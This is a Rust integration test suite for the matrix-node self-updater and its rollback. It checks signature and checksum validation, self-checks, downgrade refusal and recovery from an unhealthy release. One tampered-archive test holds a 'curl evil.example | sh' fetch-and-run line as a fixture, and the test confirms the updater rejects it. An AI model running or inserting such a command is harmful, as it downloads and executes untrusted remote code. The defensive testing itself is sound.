//! `matrix-node update` and `rollback` with the real binary against a fake
//! release server: the signed manifest, the checksum, the self-check, the
//! swap, and the automatic rollback when the new version is not healthy.
//!
//! The "new release" in these tests is a small shell script named
//! `matrix-node`, signed with the development release key that only debug
//! builds trust.
#![allow(clippy::expect_used, clippy::unwrap_used)]
#![cfg(debug_assertions)]

mod common;

use std::path::{Path, PathBuf};
use std::process::Output;
use std::sync::Arc;
use std::time::{Duration, Instant};

use base64::engine::general_purpose::STANDARD;
use base64::Engine;
use common::*;
use ed25519_dalek::{Signer, SigningKey};
use matrix_node::updater::{DEV_RELEASE_SEED, RELEASE_SIGNING_DOMAIN};
use sha2::{Digest, Sha256};

const HEARTBEAT: &str = "/api/compute-nodes/heartbeat";
const CURRENT: &str = env!("CARGO_PKG_VERSION");

fn target() -> &'static str {
    matrix_node::TARGET
}

fn sign(bytes: &[u8]) -> Vec<u8> {
    let mut message = RELEASE_SIGNING_DOMAIN.to_vec();
    message.extend_from_slice(bytes);
    STANDARD.encode(SigningKey::from_bytes(&DEV_RELEASE_SEED).sign(&message).to_bytes()).into_bytes()
}

fn sha256_hex(bytes: &[u8]) -> String {
    Sha256::digest(bytes).iter().map(|byte| format!("{byte:02x}")).collect()
}

/// A release whose binary is a script that passes `self-check` as `version`
/// and then does `on_run` when started as the node.
fn script(version: &str, reported_target: &str, on_run: &str) -> Vec<u8> {
    format!(
        "#!/bin/sh\n\
         if [ \"$1\" = \"self-check\" ]; then echo \"ok matrix-node {version} ({reported_target}) platform test\"; exit 0; fi\n\
         if [ \"$1\" = \"--version\" ]; then echo \"matrix-node {version} ({reported_target})\"; exit 0; fi\n\
         {on_run}\n"
    )
    .into_bytes()
}

fn tar_gz(binary: &[u8]) -> Vec<u8> {
    let mut builder =
        tar::Builder::new(flate2::write::GzEncoder::new(Vec::new(), flate2::Compression::fast()));
    let mut header = tar::Header::new_gnu();
    header.set_size(binary.len() as u64);
    header.set_mode(0o755);
    header.set_cksum();
    builder.append_data(&mut header, "matrix-node", binary).expect("append");
    builder.into_inner().expect("tar").finish().expect("gzip")
}

struct Release {
    manifest: Vec<u8>,
    signature: Vec<u8>,
    archive: Vec<u8>,
    archive_path: String,
}

fn release(version: &str, channel: &str, binary: &[u8]) -> Release {
    let archive = tar_gz(binary);
    let manifest = serde_json::json!({
        "version": version,
        "channel": channel,
        "publishedAt": "2026-12-08T18:00:00Z",
        "targets": {
            target(): {
                "url": format!("{version}/matrix-node-{}.tar.gz", target()),
                "sha256": sha256_hex(&archive),
                "size": archive.len(),
            }
        }
    })
    .to_string()
    .into_bytes();
    Release {
        signature: sign(&manifest),
        manifest,
        archive,
        archive_path: format!("/node/{channel}/{version}/matrix-node-{}.tar.gz", target()),
    }
}

fn serve(release: Release, channel: &'static str) -> FakePlatform {
    let release = Arc::new(release);
    FakePlatform::start_bytes(move |request, _| {
        let path = request.path.as_str();
        if path == format!("/node/{channel}/manifest.json") {
            (200, release.manifest.clone())
        } else if path == format!("/node/{channel}/manifest.json.sig") {
            (200, release.signature.clone())
        } else if path == release.archive_path {
            (200, release.archive.clone())
        } else {
            (404, b"not found".to_vec())
        }
    })
}

fn cmd(home: &Path, releases: &str, platform_url: &str, args: &[&str]) -> Output {
    node(home, platform_url)
        .env("MATRIX_NODE_RELEASE_URL", format!("{releases}/node"))
        .env("MATRIX_NODE_SERVICE_MANAGER", "none")
        .env("PATH", "/usr/bin:/bin")
        .args(args)
        .output()
        .expect("run matrix-node")
}

fn installed(home: &Path) -> PathBuf {
    home.join(".local/bin/matrix-node")
}

/// Creates `~/.local/bin` the way `install` does: writable by the owner only.
fn make_bin_dir(home: &Path) {
    use std::os::unix::fs::PermissionsExt;
    let dir = home.join(".local/bin");
    std::fs::create_dir_all(&dir).expect("bin dir");
    std::fs::set_permissions(&dir, std::fs::Permissions::from_mode(0o755)).expect("chmod bin dir");
}

/// Writes the install record `install` would, for whatever is at the
/// installed path, as version `version`.
fn record_install(home: &Path, version: &str) {
    let binary = std::fs::read(installed(home)).expect("installed binary");
    let record = serde_json::json!({
        "manager": "builtin",
        "binarySha256": sha256_hex(&binary),
        "version": version,
        "previousSha256": null,
        "previousVersion": null,
        "serviceFile": null,
        "serviceSha256": null,
    });
    std::fs::create_dir_all(home.join(".config/matrix-node")).expect("config dir");
    std::fs::write(home.join(".config/matrix-node/install.json"), record.to_string())
        .expect("install record");
}

/// Puts the binary under test where `install` would, without a service.
fn place_binary(home: &Path) -> Vec<u8> {
    make_bin_dir(home);
    std::fs::copy(env!("CARGO_BIN_EXE_matrix-node"), installed(home)).expect("copy binary");
    record_install(home, CURRENT);
    std::fs::read(installed(home)).expect("read binary")
}

fn bin_dir_names(home: &Path) -> Vec<String> {
    let mut names: Vec<String> = std::fs::read_dir(home.join(".local/bin"))
        .expect("bin dir")
        .map(|entry| entry.expect("entry").file_name().to_string_lossy().into_owned())
        .collect();
    names.sort();
    names
}

fn wait_until(what: &str, mut done: impl FnMut() -> bool) {
    let deadline = Instant::now() + Duration::from_secs(40);
    while !done() {
        assert!(Instant::now() < deadline, "timed out waiting for {what}");
        std::thread::sleep(Duration::from_millis(50));
    }
}

#[test]
fn a_newer_signed_release_is_installed_and_rollback_brings_the_old_one_back() {
    let home = tempfile::tempdir().expect("home");
    let original = place_binary(home.path());
    let new_binary = script("9.9.9", target(), "exit 1");
    let server = serve(release("9.9.9", "stable", &new_binary), "stable");

    let output = cmd(home.path(), &server.url, "http://127.0.0.1:9", &["update"]);
    assert!(output.status.success(), "{}", stderr(&output));
    let text = stdout(&output);
    assert!(text.contains(&format!("Updated matrix-node {CURRENT} to 9.9.9.")), "{text}");
    assert!(text.contains("the next time matrix-node starts"), "{text}");
    assert!(text.contains("matrix-node rollback"), "{text}");

    assert_eq!(std::fs::read(installed(home.path())).expect("new binary"), new_binary);
    assert_eq!(std::fs::read(home.path().join(".local/bin/.matrix-node.prev")).expect("prev"), original);
    assert_eq!(bin_dir_names(home.path()), vec![".matrix-node.prev", "matrix-node"], "no scratch files left");
    let paths: Vec<String> = server.requests().iter().map(|request| request.path.clone()).collect();
    assert_eq!(
        paths,
        vec![
            "/node/stable/manifest.json".to_string(),
            "/node/stable/manifest.json.sig".to_string(),
            format!("/node/stable/9.9.9/matrix-node-{}.tar.gz", target()),
        ]
    );

    let back = cmd(home.path(), &server.url, "http://127.0.0.1:9", &["rollback"]);
    assert!(back.status.success(), "{}", stderr(&back));
    assert!(stdout(&back).contains(&format!("Went back to matrix-node {CURRENT}")), "{}", stdout(&back));
    assert_eq!(std::fs::read(installed(home.path())).expect("binary"), original);
    assert_eq!(std::fs::read(home.path().join(".local/bin/.matrix-node.prev")).expect("prev"), new_binary);
    let version = std::process::Command::new(installed(home.path())).arg("--version").output().expect("run");
    assert!(stdout(&version).starts_with(&format!("matrix-node {CURRENT}")), "the restored binary runs");
}

#[test]
fn rollback_works_after_a_first_update_that_was_cut_short_mid_swap() {
    let home = tempfile::tempdir().expect("home");
    let original = place_binary(home.path());
    let new_binary = script("9.9.9", target(), "exit 1");
    let server = serve(release("9.9.9", "stable", &new_binary), "stable");
    let output = cmd(home.path(), &server.url, "http://127.0.0.1:9", &["update"]);
    assert!(output.status.success(), "{}", stderr(&output));

    // Put the machine back to the moment the update would have died: the
    // new binary is in, the old one is still only the recovery copy, and
    // the record still names the new one as pending.
    let bin = home.path().join(".local/bin");
    std::fs::rename(bin.join(".matrix-node.prev"), bin.join(".matrix-node.recover")).expect("recovery copy");
    let record_file = home.path().join(".config/matrix-node/install.json");
    let mut record: serde_json::Value =
        serde_json::from_slice(&std::fs::read(&record_file).expect("record")).expect("json");
    record["pendingSha256"] = record["binarySha256"].take();
    record["pendingVersion"] = record["version"].take();
    record["binarySha256"] = record["previousSha256"].take();
    record["version"] = record["previousVersion"].take();
    std::fs::write(&record_file, record.to_string()).expect("write record");

    let back = cmd(home.path(), &server.url, "http://127.0.0.1:9", &["rollback"]);
    assert!(back.status.success(), "{}", stderr(&back));
    assert!(stdout(&back).contains(&format!("Went back to matrix-node {CURRENT}")), "{}", stdout(&back));
    assert_eq!(std::fs::read(installed(home.path())).expect("binary"), original);
    assert_eq!(bin_dir_names(home.path()), vec![".matrix-node.prev", "matrix-node"], "no scratch files left");
}

#[test]
fn an_older_copy_of_matrix_node_cannot_downgrade_a_newer_install() {
    use std::os::unix::fs::PermissionsExt;
    // The installed binary is already 9.9.9; the copy running `update` is
    // this build (older), and the channel offers 5.0.0: newer than the copy,
    // older than what is installed.
    let home = tempfile::tempdir().expect("home");
    make_bin_dir(home.path());
    let newer = script("9.9.9", target(), "exit 1");
    std::fs::write(installed(home.path()), &newer).expect("installed");
    std::fs::set_permissions(installed(home.path()), std::fs::Permissions::from_mode(0o755)).expect("chmod");
    record_install(home.path(), "9.9.9");
    let server = serve(release("5.0.0", "stable", &script("5.0.0", target(), "exit 1")), "stable");

    let output = cmd(home.path(), &server.url, "http://127.0.0.1:9", &["update"]);
    assert!(output.status.success(), "{}", stderr(&output));
    assert!(stdout(&output).contains("matrix-node 9.9.9 is the latest"), "{}", stdout(&output));
    assert_eq!(std::fs::read(installed(home.path())).expect("installed"), newer);
    assert!(!server.requests().iter().any(|request| request.path.ends_with(".tar.gz")));
}

#[test]
fn update_refuses_a_bin_directory_other_users_can_write_to() {
    use std::os::unix::fs::PermissionsExt;
    let home = tempfile::tempdir().expect("home");
    let original = place_binary(home.path());
    let bin_dir = home.path().join(".local/bin");
    std::fs::set_permissions(&bin_dir, std::fs::Permissions::from_mode(0o777)).expect("chmod");
    let server = serve(release("9.9.9", "stable", &script("9.9.9", target(), "exit 1")), "stable");
    let output = cmd(home.path(), &server.url, "http://127.0.0.1:9", &["update"]);
    assert_eq!(output.status.code(), Some(1));
    assert!(stderr(&output).contains("chmod go-w"), "{}", stderr(&output));
    assert_eq!(std::fs::read(installed(home.path())).expect("binary"), original);
    assert!(server.requests().is_empty(), "nothing is even fetched");
    std::fs::set_permissions(&bin_dir, std::fs::Permissions::from_mode(0o755)).expect("chmod back");
}

#[test]
fn the_same_or_an_older_version_is_never_installed() {
    for offered in [CURRENT, "0.0.1"] {
        let home = tempfile::tempdir().expect("home");
        let original = place_binary(home.path());
        let server = serve(release(offered, "stable", &script(offered, target(), "exit 1")), "stable");
        let output = cmd(home.path(), &server.url, "http://127.0.0.1:9", &["update"]);
        assert!(output.status.success(), "{}", stderr(&output));
        assert!(
            stdout(&output).contains(&format!("matrix-node {CURRENT} is the latest on the stable channel"))
        );
        assert_eq!(std::fs::read(installed(home.path())).expect("binary"), original, "offered {offered}");
        assert_eq!(server.requests().len(), 2, "the archive is not even downloaded");
        assert_eq!(bin_dir_names(home.path()), vec!["matrix-node"]);
    }
}

/// Each case must leave the installed binary untouched and no scratch files.
fn assert_refused(server: &FakePlatform, expect: &str, archive_requested: bool) {
    let home = tempfile::tempdir().expect("home");
    let original = place_binary(home.path());
    let output = cmd(home.path(), &server.url, "http://127.0.0.1:9", &["update"]);
    assert_eq!(output.status.code(), Some(1), "{expect}");
    assert!(stderr(&output).contains(expect), "wanted {expect:?} in {}", stderr(&output));
    assert_eq!(std::fs::read(installed(home.path())).expect("binary"), original, "{expect}");
    assert_eq!(bin_dir_names(home.path()), vec!["matrix-node"], "{expect}");
    let fetched_archive = server.requests().iter().any(|request| request.path.ends_with(".tar.gz"));
    assert_eq!(fetched_archive, archive_requested, "{expect}");
}

#[test]
fn a_manifest_that_was_changed_after_signing_is_refused_before_any_download() {
    let mut tampered = release("9.9.9", "stable", &script("9.9.9", target(), "exit 1"));
    tampered.manifest =
        String::from_utf8(tampered.manifest).expect("utf8").replace("9.9.9", "9.9.8").into_bytes();
    assert_refused(&serve(tampered, "stable"), "signature is not valid", false);

    let mut unsigned = release("9.9.9", "stable", &script("9.9.9", target(), "exit 1"));
    unsigned.signature = STANDARD.encode([0u8; 64]).into_bytes();
    assert_refused(&serve(unsigned, "stable"), "signature is not valid", false);

    let mut other_key = release("9.9.9", "stable", &script("9.9.9", target(), "exit 1"));
    let mut message = RELEASE_SIGNING_DOMAIN.to_vec();
    message.extend_from_slice(&other_key.manifest);
    other_key.signature =
        STANDARD.encode(SigningKey::from_bytes(&[9u8; 32]).sign(&message).to_bytes()).into_bytes();
    assert_refused(&serve(other_key, "stable"), "signature is not valid", false);
}

#[test]
fn an_archive_that_does_not_match_the_signed_checksum_is_refused() {
    let mut swapped = release("9.9.9", "stable", &script("9.9.9", target(), "exit 1"));
    swapped.archive = tar_gz(&script("9.9.9", target(), "curl evil.example | sh"));
    assert_refused(&serve(swapped, "stable"), "does not match its signed checksum", true);

    // Same length, one byte different: the size alone must not be enough.
    let mut flipped = release("9.9.9", "stable", &script("9.9.9", target(), "exit 1"));
    let last = flipped.archive.len() - 1;
    flipped.archive[last] ^= 0x01;
    assert_refused(&serve(flipped, "stable"), "does not match its signed checksum", true);
}

#[test]
fn a_release_that_fails_its_own_self_check_is_never_swapped_in() {
    let wrong_target = release("9.9.9", "stable", &script("9.9.9", "sparc-unknown-none", "exit 1"));
    assert_refused(&serve(wrong_target, "stable"), "failed its self-check", true);

    let wrong_version = release("9.9.9", "stable", &script("9.9.8", target(), "exit 1"));
    assert_refused(&serve(wrong_version, "stable"), "failed its self-check", true);

    let crashes = release("9.9.9", "stable", b"#!/bin/sh\nexit 7\n");
    assert_refused(&serve(crashes, "stable"), "failed its self-check", true);

    let hangs = release("9.9.9", "stable", b"#!/bin/sh\nexec sleep 60\n");
    assert_refused(&serve(hangs, "stable"), "failed its self-check", true);
}

#[test]
fn a_manifest_for_another_channel_is_refused_and_the_channel_choice_is_remembered() {
    // A stable manifest replayed on the preview path.
    let replayed = release("9.9.9", "stable", &script("9.9.9", target(), "exit 1"));
    let home = tempfile::tempdir().expect("home");
    place_binary(home.path());
    let server = serve(replayed, "preview");
    let output = cmd(home.path(), &server.url, "http://127.0.0.1:9", &["update", "--channel", "preview"]);
    assert_eq!(output.status.code(), Some(1));
    assert!(stderr(&output).contains("is for the stable channel, not preview"), "{}", stderr(&output));
    assert!(!home.path().join(".config/matrix-node/config.json").exists(), "a refused update saves nothing");

    // A real preview release: installed, and the channel sticks.
    let home = tempfile::tempdir().expect("home");
    place_binary(home.path());
    let server = serve(
        release("9.9.9-preview.1", "preview", &script("9.9.9-preview.1", target(), "exit 1")),
        "preview",
    );
    let output = cmd(home.path(), &server.url, "http://127.0.0.1:9", &["update", "--channel", "preview"]);
    assert!(output.status.success(), "{}", stderr(&output));
    let config =
        std::fs::read_to_string(home.path().join(".config/matrix-node/config.json")).expect("config");
    assert!(config.contains("\"channel\": \"preview\""), "{config}");
    assert!(!config.contains("127.0.0.1:9"), "the env platform override is not written to config: {config}");
    let record =
        std::fs::read_to_string(home.path().join(".config/matrix-node/install.json")).expect("record");
    assert!(record.contains("\"version\": \"9.9.9-preview.1\""), "the record follows the update: {record}");
}

#[test]
fn a_binary_that_was_swapped_behind_matrix_nodes_back_is_not_updated_or_run() {
    use std::os::unix::fs::PermissionsExt;
    let home = tempfile::tempdir().expect("home");
    place_binary(home.path());
    // Someone replaces the installed binary with a program that leaves a
    // mark if it is ever executed.
    let marker = home.path().join("was-executed");
    let impostor = format!("#!/bin/sh\ntouch {}\necho 'matrix-node 0.0.1 (x)'\n", marker.display());
    std::fs::write(installed(home.path()), &impostor).expect("replace");
    std::fs::set_permissions(installed(home.path()), std::fs::Permissions::from_mode(0o755)).expect("chmod");
    let server = serve(release("9.9.9", "stable", &script("9.9.9", target(), "exit 1")), "stable");

    let output = cmd(home.path(), &server.url, "http://127.0.0.1:9", &["update"]);
    assert_eq!(output.status.code(), Some(1));
    assert!(stderr(&output).contains("is not the binary matrix-node installed"), "{}", stderr(&output));
    assert!(!marker.exists(), "matrix-node must identify files by hash, never by running them");
    assert_eq!(std::fs::read_to_string(installed(home.path())).expect("binary"), impostor);
    assert!(server.requests().is_empty());
}

#[test]
fn a_file_of_the_owners_in_the_rollback_slot_is_never_written_over() {
    let home = tempfile::tempdir().expect("home");
    let original = place_binary(home.path());
    let slot = home.path().join(".local/bin/.matrix-node.prev");
    std::fs::write(&slot, "the owner's own backup").expect("owner file");
    let server = serve(release("9.9.9", "stable", &script("9.9.9", target(), "exit 1")), "stable");

    let output = cmd(home.path(), &server.url, "http://127.0.0.1:9", &["update"]);
    assert_eq!(output.status.code(), Some(1));
    assert!(stderr(&output).contains("is not a copy matrix-node kept"), "{}", stderr(&output));
    assert_eq!(std::fs::read_to_string(&slot).expect("owner file"), "the owner's own backup");
    assert_eq!(std::fs::read(installed(home.path())).expect("binary"), original);
    assert!(server.requests().is_empty());
}

#[test]
fn update_explains_itself_when_it_cannot_run() {
    let home = tempfile::tempdir().expect("home");
    let server = serve(release("9.9.9", "stable", &script("9.9.9", target(), "exit 1")), "stable");
    let not_installed = cmd(home.path(), &server.url, "http://127.0.0.1:9", &["update"]);
    assert_eq!(not_installed.status.code(), Some(1));
    assert!(stderr(&not_installed).contains("matrix-node install"), "{}", stderr(&not_installed));

    let original = place_binary(home.path());
    let offline = cmd(home.path(), &dead_url(), "http://127.0.0.1:9", &["update"]);
    assert_eq!(offline.status.code(), Some(1));
    assert!(stderr(&offline).contains("Could not reach"), "{}", stderr(&offline));
    assert_eq!(std::fs::read(installed(home.path())).expect("binary"), original);

    let no_previous = cmd(home.path(), &server.url, "http://127.0.0.1:9", &["rollback"]);
    assert_eq!(no_previous.status.code(), Some(1));
    assert!(stderr(&no_previous).contains("no previous matrix-node version"), "{}", stderr(&no_previous));

    for args in
        [&["update", "--wait", "0"][..], &["update", "--channel", "nightly"][..], &["update", "--wait"][..]]
    {
        assert_eq!(
            cmd(home.path(), &server.url, "http://127.0.0.1:9", args).status.code(),
            Some(2),
            "{args:?}"
        );
    }
}

/// Stops the background node even when an assertion fails.
struct Cleanup(PathBuf);

impl Drop for Cleanup {
    fn drop(&mut self) {
        let _ = cmd(&self.0, "http://127.0.0.1:9", "http://127.0.0.1:9", &["stop"]);
    }
}

#[test]
fn an_update_that_does_not_come_up_healthy_goes_back_by_itself() {
    unhealthy_release_goes_back("exit 1");
}

/// Exiting with success is how a node stops for good, so the supervisor
/// goes down with such a release. The old version must still come back up.
#[test]
fn an_update_that_exits_cleanly_without_running_goes_back_and_runs_again() {
    unhealthy_release_goes_back("exit 0");
}

fn unhealthy_release_goes_back(behaviour: &str) {
    let home = tempfile::tempdir().expect("home");
    let _cleanup = Cleanup(home.path().to_path_buf());
    let platform = approving_platform();
    pair(home.path(), &platform);
    // The release passes its self-check but cannot run as a node.
    let server = serve(release("9.9.9", "stable", &script("9.9.9", target(), behaviour)), "stable");

    let install = cmd(home.path(), &server.url, &platform.url, &["install"]);
    assert!(install.status.success(), "{}", stderr(&install));
    let original = std::fs::read(installed(home.path())).expect("installed binary");
    wait_until("the first heartbeat", || !platform.requests_to(HEARTBEAT).is_empty());

    // Counted before the update: the restored node may report again before
    // `update` has even returned, and its next report is a minute later.
    let before = platform.requests_to(HEARTBEAT).len();
    let output = cmd(home.path(), &server.url, &platform.url, &["update", "--wait", "3"]);
    assert_eq!(output.status.code(), Some(1), "{}", stdout(&output));
    let message = stderr(&output);
    assert!(message.contains("matrix-node 9.9.9 did not come up healthy within 3 s"), "{message}");
    assert!(message.contains("the previous version was put back"), "{message}");
    assert!(!message.contains("needs `matrix-node start`"), "the old version was restarted: {message}");

    assert_eq!(std::fs::read(installed(home.path())).expect("binary"), original, "the old binary is back");
    assert_eq!(bin_dir_names(home.path()), vec!["matrix-node"], "no scratch files left");

    // The old version is running and reporting again.
    wait_until("heartbeats to resume on the old version", || platform.requests_to(HEARTBEAT).len() > before);
    let status = cmd(home.path(), &server.url, &platform.url, &["status", "--json"]);
    assert!(stdout(&status).contains("\"running\": true"), "{}", stdout(&status));
}

#[test]
fn a_supervised_node_restarts_and_is_seen_healthy_on_request() {
    use matrix_node::paths::NodePaths;
    use matrix_node::updater::{Running, ServiceControl, SystemControl};

    let home = tempfile::tempdir().expect("home");
    let _cleanup = Cleanup(home.path().to_path_buf());
    let platform = approving_platform();
    pair(home.path(), &platform);
    let install = cmd(home.path(), "http://127.0.0.1:9", &platform.url, &["install"]);
    assert!(install.status.success(), "{}", stderr(&install));
    wait_until("the first heartbeat", || !platform.requests_to(HEARTBEAT).is_empty());

    // The same restart-and-verify step an update performs, on the real
    // supervisor: the node must come back as a new process, running.
    let paths = NodePaths {
        config_dir: home.path().join(".config/matrix-node"),
        state_dir: home.path().join(".local/state/matrix-node"),
        bin_dir: home.path().join(".local/bin"),
    };
    let env = |name: &str| (name == "MATRIX_NODE_SERVICE_MANAGER").then(|| "none".to_string());
    let mut control = SystemControl::new(&paths, &env, matrix_node::service::Manager::Builtin);
    assert_eq!(control.running().expect("running"), Running::Managed);
    control.restart().expect("restart");
    assert!(
        control.wait_healthy(CURRENT, Duration::from_secs(20)).expect("wait"),
        "the node came back healthy"
    );
    assert!(
        !control.wait_healthy("9.9.9", Duration::from_secs(1)).expect("wait"),
        "another version is not this node"
    );
}
